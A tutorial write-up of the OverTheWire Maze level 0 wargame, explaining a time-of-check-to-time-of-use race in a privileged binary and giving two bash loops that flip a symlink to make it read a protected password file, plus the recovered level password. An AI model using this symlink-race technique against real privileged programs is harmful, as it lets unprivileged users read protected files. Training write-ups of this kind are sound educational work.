---
title: "OverTheWire Maze — Level 0"
description: "A step by step tutorial for OverTheWire Maze Level 0."
pubDate: "2025-02-24"
slug: "overTheWire-Maze-Level-0"
category: "Reverse Engineering"
series: "maze"
seriesOrder: 0
difficulty: "Advanced"
tags: ["overthewire", "reverse-engineering", "race-condition", "linux", "ssh"]
officialUrl: "https://overthewire.org/wargames/maze/maze0.html"
comments: true
readingTime: 2
---

## Login

```bash
ssh maze0@maze.labs.overthewire.org -p 2225
# password: maze0
````

Once logged in, you will find the binary **/maze/maze0** and need to exploit it.

![ssh](/assets/images/maze/level-0/ssh.jpg)
---

## Task

The program `maze0` checks for a specific file under `/tmp` and prints its contents if accessible.
Decompiled pseudocode (simplified):

```c
int main() {
  char buf[20];
  memset(buf, 0, 20);

  if (access("/tmp/128ecf542a35ac5270a87dc740918404", 4) == 0) {
    int fd = open("/tmp/128ecf542a35ac5270a87dc740918404", 0);
    if (fd < 0) exit(-1);
    read(fd, buf, 19);
    write(1, buf, 19);
  }
  return 0;
}
```

So the program:

1. Checks if `/tmp/128ecf542a35ac5270a87dc740918404` exists and is readable.
2. Opens it and prints its contents.

We want it to read `/etc/maze_pass/maze1`, but `maze0` itself has higher privileges than us.

---

## A little bit of Theory

This is a **TOCTOU (Time-Of-Check-To-Time-Of-Use)** vulnerability, a classic race condition.

* First the program **checks** (`access()`) if the file is readable.
* Then it **opens** the same path.
* If we swap the file between those two steps, we can trick it.

Key idea:

* When `access()` runs, let the symlink point to something we can read.
* Immediately after, flip the symlink to `/etc/maze_pass/maze1`.
* If timed correctly, the `open()` will read the real password file.

---

## Solution

We’ll use two loops in parallel:

**Script 1: spam the vulnerable binary**

```bash
while true; do
    /maze/maze0
done
```

**Script 2: flip the symlink rapidly**

```bash
while true; do
    ln -sf /etc/maze_pass/maze0 /tmp/128ecf542a35ac5270a87dc740918404
    ln -sf /etc/maze_pass/maze1 /tmp/128ecf542a35ac5270a87dc740918404
done
```

Explanation:

* `ln -sf` creates a symbolic link (overwrite if exists).
* We alternate between a file we can read (`maze0`) and the target password file (`maze1`).
* Running both scripts together will eventually hit the right timing.

After a few tries, the program will print the contents of `/etc/maze_pass/maze1`.

**Password obtained:**

```
hashaachon
```

---

## Troubleshooting

* If nothing prints: make sure both loops are running in separate terminals.
* If `/tmp/...` path disappears: just recreate it with `ln -sf`.
* Race conditions are probabilistic — patience is part of the exploit 😉.

---

**Congrats 🎉** You now have the password for **maze1** and can move to the next level.

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

